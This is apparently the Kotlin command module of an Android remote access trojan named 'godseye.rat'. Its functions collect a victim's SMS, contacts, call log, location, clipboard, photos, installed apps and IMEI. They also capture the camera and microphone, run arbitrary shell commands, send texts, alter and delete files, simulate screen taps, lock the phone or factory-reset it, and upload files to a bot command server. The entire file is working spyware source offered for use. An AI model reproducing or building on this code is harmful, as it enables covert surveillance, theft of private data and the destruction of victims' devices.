package com.godseye.rat

import android.annotation.SuppressLint
import android.content.Context
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.provider.CallLog
import android.provider.ContactsContract
import android.telephony.SmsManager
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import android.util.Base64

object Cmd {

    // ── SMS inbox ─────────────────────────────────────────────────────────
    fun smsJson(ctx: Context): String {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                Uri.parse("content://sms/inbox"),
                arrayOf("address", "body", "date"),
                null, null, "date DESC LIMIT 200"
            )?.use { c ->
                while (c.moveToNext()) out.put(
                    JSONObject().put("from", c.getString(0))
                        .put("body", c.getString(1)).put("ts", c.getLong(2)))
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "sms").put("data", out).toString()
    }

    // ── Contacts ──────────────────────────────────────────────────────────
    fun contactsJson(ctx: Context): String {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER),
                null, null, null
            )?.use { c ->
                while (c.moveToNext()) out.put(
                    JSONObject().put("name", c.getString(0)).put("num", c.getString(1)))
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "contacts").put("data", out).toString()
    }

    // ── Call log ──────────────────────────────────────────────────────────
    fun callsJson(ctx: Context): String {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf("number", "type", "date", "duration"),
                null, null, "date DESC LIMIT 200"
            )?.use { c ->
                while (c.moveToNext()) out.put(
                    JSONObject().put("num", c.getString(0)).put("type", c.getInt(1))
                        .put("ts", c.getLong(2)).put("dur", c.getLong(3)))
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "calls").put("data", out).toString()
    }

    // ── File listing ──────────────────────────────────────────────────────
    fun filesJson(path: String): String {
        val out = JSONArray()
        try {
            File(path).listFiles()
                ?.sortedWith(compareByDescending { it.isDirectory })
                ?.forEach {
                    out.put(JSONObject().put("name", it.name).put("dir", it.isDirectory)
                        .put("size", it.length()).put("modified", it.lastModified()))
                }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "files").put("path", path).put("data", out).toString()
    }

    // ── Recursive tree ────────────────────────────────────────────────────
    fun treeJson(path: String, depth: Int): String {
        fun walk(f: File, d: Int): JSONObject {
            val o = JSONObject().put("name", f.name).put("dir", f.isDirectory).put("size", f.length())
            if (f.isDirectory && d > 0) {
                val kids = JSONArray()
                try { f.listFiles()?.forEach { kids.put(walk(it, d - 1)) } } catch (_: Throwable) {}
                o.put("kids", kids)
            }
            return o
        }
        return JSONObject().put("type", "tree").put("root", walk(File(path), depth)).toString()
    }

    // ── Read file (base64, max 4 MB inline) ───────────────────────────────
    fun readFile(path: String): String {
        return try {
            val f = File(path)
            if (!f.exists()) return err("read", "not_found")
            if (f.length() > 4_000_000L) return err("read", "too_large: use upload cmd")
            JSONObject().put("type", "read").put("path", path)
                .put("b64", Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)).toString()
        } catch (t: Throwable) { err("read", t.message ?: "fail") }
    }

    // ── Write file ────────────────────────────────────────────────────────
    fun writeFile(path: String, b64: String): String {
        return try {
            val bytes = Base64.decode(b64, Base64.NO_WRAP)
            val f = File(path); f.parentFile?.mkdirs()
            FileOutputStream(f).use { it.write(bytes) }
            JSONObject().put("type", "write_ok").put("path", path).put("bytes", bytes.size).toString()
        } catch (t: Throwable) { err("write", t.message ?: "fail") }
    }

    // ── Delete file ───────────────────────────────────────────────────────
    fun deleteFile(path: String): String {
        return try {
            val ok = File(path).delete()
            JSONObject().put("type", "delete").put("path", path).put("ok", ok).toString()
        } catch (t: Throwable) { err("delete", t.message ?: "fail") }
    }

    // ── Location ──────────────────────────────────────────────────────────
    @SuppressLint("MissingPermission")
    fun locJson(ctx: Context): String {
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val p = try {
            lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER)
        } catch (_: Throwable) { null }
        return JSONObject().put("type", "loc")
            .put("lat", p?.latitude ?: 0.0).put("lon", p?.longitude ?: 0.0)
            .put("acc", p?.accuracy ?: -1f).put("ts", p?.time ?: 0L).toString()
    }

    // ── Clipboard ─────────────────────────────────────────────────────────
    fun clipboard(ctx: Context): String {
        val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE)
                 as android.content.ClipboardManager
        val data = try { cm.primaryClip?.getItemAt(0)?.text?.toString() ?: "" }
                   catch (_: Throwable) { "" }
        return JSONObject().put("type", "clip").put("data", data).toString()
    }

    // ── Set clipboard ─────────────────────────────────────────────────────
    fun setClipboard(ctx: Context, text: String): String {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE)
                     as android.content.ClipboardManager
            cm.setPrimaryClip(android.content.ClipData.newPlainText("", text))
            JSONObject().put("type", "clip_set").put("status", "ok").toString()
        } catch (t: Throwable) { err("clip_set", t.message ?: "fail") }
    }

    // ── Installed apps ────────────────────────────────────────────────────
    fun appsJson(ctx: Context): String {
        val pm = ctx.packageManager
        val out = JSONArray()
        try {
            pm.getInstalledPackages(0).forEach { p ->
                out.put(JSONObject().put("pkg", p.packageName)
                    .put("label", p.applicationInfo?.loadLabel(pm)?.toString() ?: "")
                    .put("sys", ((p.applicationInfo?.flags ?: 0) and
                                android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0)
                    .put("ver", p.versionName ?: ""))
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "apps").put("data", out).toString()
    }

    // ── Full clone snapshot ───────────────────────────────────────────────
    fun cloneSnapshot(ctx: Context): String {
        val j = JSONObject().put("type", "clone")
        j.put("sms",      JSONObject(smsJson(ctx)).optJSONArray("data")      ?: JSONArray())
        j.put("contacts", JSONObject(contactsJson(ctx)).optJSONArray("data") ?: JSONArray())
        j.put("calls",    JSONObject(callsJson(ctx)).optJSONArray("data")    ?: JSONArray())
        j.put("apps",     JSONObject(appsJson(ctx)).optJSONArray("data")     ?: JSONArray())
        j.put("loc",      JSONObject(locJson(ctx)))
        j.put("clip",     JSONObject(clipboard(ctx)).optString("data", ""))
        j.put("photos",   JSONObject(MediaIndex.listPhotos(ctx, 50)).optJSONArray("data") ?: JSONArray())
        j.put("device",   JSONObject()
            .put("model",   Build.MODEL).put("brand",   Build.BRAND)
            .put("android", Build.VERSION.RELEASE).put("sdk", Build.VERSION.SDK_INT)
            .put("product", Build.PRODUCT).put("imei", getImei(ctx)))
        return j.toString()
    }

    // ── Camera capture (single frame) ─────────────────────────────────────
    fun photoJson(ctx: Context, camIndex: Int): String {
        val bytes = CamCapture.capture(ctx, camIndex)
            ?: return err("photo", "capture_failed")
        return JSONObject().put("type", "photo").put("cam", camIndex)
            .put("b64", Base64.encodeToString(bytes, Base64.NO_WRAP))
            .put("bytes", bytes.size).toString()
    }

    // ── Live camera stream start/stop ─────────────────────────────────────
    fun camStreamStart(ctx: Context, camIndex: Int, fps: Int): String =
        LiveCamera.start(ctx, camIndex, fps)

    fun camStreamStop(): String = LiveCamera.stop()

    // ── Mic record ────────────────────────────────────────────────────────
    fun micRecord(ctx: Context, durationMs: Long): String {
        val tmp = File(ctx.cacheDir, "mic_${System.currentTimeMillis()}.m4a")
        val ok  = MicRecord.record(ctx, tmp, durationMs)
        if (!ok || !tmp.exists()) return err("mic", "record_failed")
        val b64 = Base64.encodeToString(tmp.readBytes(), Base64.NO_WRAP)
        tmp.delete()
        return JSONObject().put("type", "mic").put("dur_ms", durationMs)
            .put("b64", b64).toString()
    }

    // ── Shell exec ────────────────────────────────────────────────────────
    fun shellExec(cmd: String, timeoutMs: Long = 10_000L): String {
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            // Drain both pipes concurrently — a process emitting >64KB on one
            // stream would otherwise block forever on the pipe buffer.
            val outBuf = StringBuilder()
            val errBuf = StringBuilder()
            val t1 = Thread {
                try {
                    proc.inputStream.bufferedReader().forEachLine {
                        if (outBuf.length < 64_000) outBuf.append(it).append('\n')
                    }
                } catch (_: Throwable) {}
            }
            val t2 = Thread {
                try {
                    proc.errorStream.bufferedReader().forEachLine {
                        if (errBuf.length < 8_000) errBuf.append(it).append('\n')
                    }
                } catch (_: Throwable) {}
            }
            t1.start(); t2.start()
            val finished = proc.waitFor(timeoutMs, java.util.concurrent.TimeUnit.MILLISECONDS)
            if (!finished) proc.destroy()
            t1.join(2_000); t2.join(2_000)
            JSONObject().put("type", "shell").put("cmd", cmd)
                .put("stdout", outBuf.toString().take(32_000))
                .put("stderr", errBuf.toString().take(4_000))
                .put("exit", if (finished) proc.exitValue() else -1).toString()
        } catch (t: Throwable) { err("shell", t.message ?: "fail") }
    }

    // ── Send SMS ──────────────────────────────────────────────────────────
    fun sendSms(ctx: Context, to: String, body: String) {
        try {
            val sm = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                ctx.getSystemService(SmsManager::class.java)
            else @Suppress("DEPRECATION") SmsManager.getDefault()
            sm?.sendTextMessage(to, null, body, null, null)
        } catch (_: Throwable) {}
    }

    // ── Upload file (chunked multipart) ───────────────────────────────────
    fun uploadFile(ctx: Context, path: String): String {
        val f = File(path)
        if (!f.exists()) return err("upload", "not_found")
        if (f.length() > 50_000_000L) return err("upload", "too_large")
        return try {
            val boundary = "GE${System.currentTimeMillis()}"
            val conn = URL("${Config.httpBase()}/api/bot/upload").openConnection()
                       as HttpURLConnection
            conn.requestMethod = "POST"; conn.doOutput = true
            conn.connectTimeout = 30_000; conn.readTimeout = 60_000
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
            conn.setRequestProperty("X-Bot-Id", Config.botId)
            conn.setRequestProperty("X-Token",  Config.tokenHash)
            conn.setRequestProperty("X-Path",   path)
            val out: OutputStream = conn.outputStream
            val nl = "\r\n"
            fun part(name: String, value: String) {
                out.write("--$boundary$nl".toByteArray())
                out.write("Content-Disposition: form-data; name=\"$name\"$nl$nl".toByteArray())
                out.write("$value$nl".toByteArray())
            }
            part("bot_id", Config.botId); part("path", path); part("size", f.length().toString())
            out.write("--$boundary$nl".toByteArray())
            out.write("Content-Disposition: form-data; name=\"file\"; filename=\"${f.name}\"$nl".toByteArray())
            out.write("Content-Type: application/octet-stream$nl$nl".toByteArray())
            f.inputStream().copyTo(out)
            out.write("$nl--$boundary--$nl".toByteArray()); out.flush()
            val code = conn.responseCode; conn.disconnect()
            JSONObject().put("type", "upload_ok").put("path", path).put("http", code).toString()
        } catch (t: Throwable) { err("upload", t.message ?: "fail") }
    }

    // ── Screen interaction ─────────────────────────────────────────────────
    fun tap(x: Float, y: Float)                              = ScreenInteract.tap(x, y)
    fun swipe(x1: Float, y1: Float, x2: Float, y2: Float, ms: Long) =
        ScreenInteract.swipe(x1, y1, x2, y2, ms)
    fun longPress(x: Float, y: Float)                        = ScreenInteract.longPress(x, y)
    fun typeText(text: String)                                = ScreenInteract.typeText(text)
    fun pressBack()                                           = ScreenInteract.pressBack()
    fun pressHome()                                           = ScreenInteract.pressHome()
    fun pressRecents()                                        = ScreenInteract.pressRecents()
    fun pressNotifications()                                  = ScreenInteract.pressNotifications()
    fun openApp(ctx: Context, pkg: String)                   = ScreenInteract.openApp(ctx, pkg)
    fun dumpScreen()                                         = ScreenInteract.dumpScreen()
    fun clickText(text: String)                              = ScreenInteract.clickText(text)

    // ── Media ─────────────────────────────────────────────────────────────
    fun listPhotos(ctx: Context, limit: Int)   = MediaIndex.listPhotos(ctx, limit)
    fun listVideos(ctx: Context, limit: Int)   = MediaIndex.listVideos(ctx, limit)
    fun getPhoto(ctx: Context, id: Long)       = MediaIndex.getPhoto(ctx, id)
    fun deletePhoto(ctx: Context, id: Long)    = MediaIndex.deletePhoto(ctx, id)

    // ── Notifications ─────────────────────────────────────────────────────
    fun sendNotif(ctx: Context, title: String, body: String,
                  ticker: String, pkgToOpen: String, bigText: Boolean) =
        NotifSender.send(ctx, title, body, ticker, pkgToOpen, bigText)

    fun cancelNotifs(ctx: Context) = NotifSender.cancelAll(ctx)

    // ── Factory reset ─────────────────────────────────────────────────────
    fun factoryReset(ctx: Context) = ScreenInteract.factoryReset(ctx)

    // ── Lock screen ───────────────────────────────────────────────────────
    fun lockScreen(ctx: Context): String {
        return try {
            val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE)
                      as android.app.admin.DevicePolicyManager
            val comp = android.content.ComponentName(ctx, RatAdminReceiver::class.java)
            if (dpm.isAdminActive(comp)) {
                dpm.lockNow()
                JSONObject().put("type", "lock").put("status", "ok").toString()
            } else {
                err("lock", "admin_not_active")
            }
        } catch (t: Throwable) { err("lock", t.message ?: "fail") }
    }

    // ── Vibrate ───────────────────────────────────────────────────────────
    fun vibrate(ctx: Context, ms: Long): String {
        return try {
            val vib = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                val vm = ctx.getSystemService(android.os.VibratorManager::class.java)
                vm?.defaultVibrator
            } else {
                @Suppress("DEPRECATION")
                ctx.getSystemService(Context.VIBRATOR_SERVICE) as android.os.Vibrator
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vib?.vibrate(android.os.VibrationEffect.createOneShot(ms,
                    android.os.VibrationEffect.DEFAULT_AMPLITUDE))
            } else {
                @Suppress("DEPRECATION")
                vib?.vibrate(ms)
            }
            JSONObject().put("type", "vibrate").put("ms", ms).put("status", "ok").toString()
        } catch (t: Throwable) { err("vibrate", t.message ?: "fail") }
    }

    // ── Torch ─────────────────────────────────────────────────────────────
    fun torch(ctx: Context, on: Boolean): String {
        return try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M)
                return err("torch", "requires API 23+")
            val cm = ctx.getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
            val id = cm.cameraIdList.firstOrNull() ?: return err("torch", "no_camera")
            cm.setTorchMode(id, on)
            JSONObject().put("type", "torch").put("on", on).put("status", "ok").toString()
        } catch (t: Throwable) { err("torch", t.message ?: "fail") }
    }

    // ── Helpers ───────────────────────────────────────────────────────────
    private fun err(type: String, msg: String) =
        JSONObject().put("type", type).put("error", msg).toString()

    @SuppressLint("HardwareIds", "MissingPermission")
    private fun getImei(ctx: Context): String {
        return try {
            val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE)
                     as android.telephony.TelephonyManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) "restricted_api30+"
            else @Suppress("DEPRECATION") tm.deviceId ?: "unknown"
        } catch (_: Throwable) { "unknown" }
    }
}
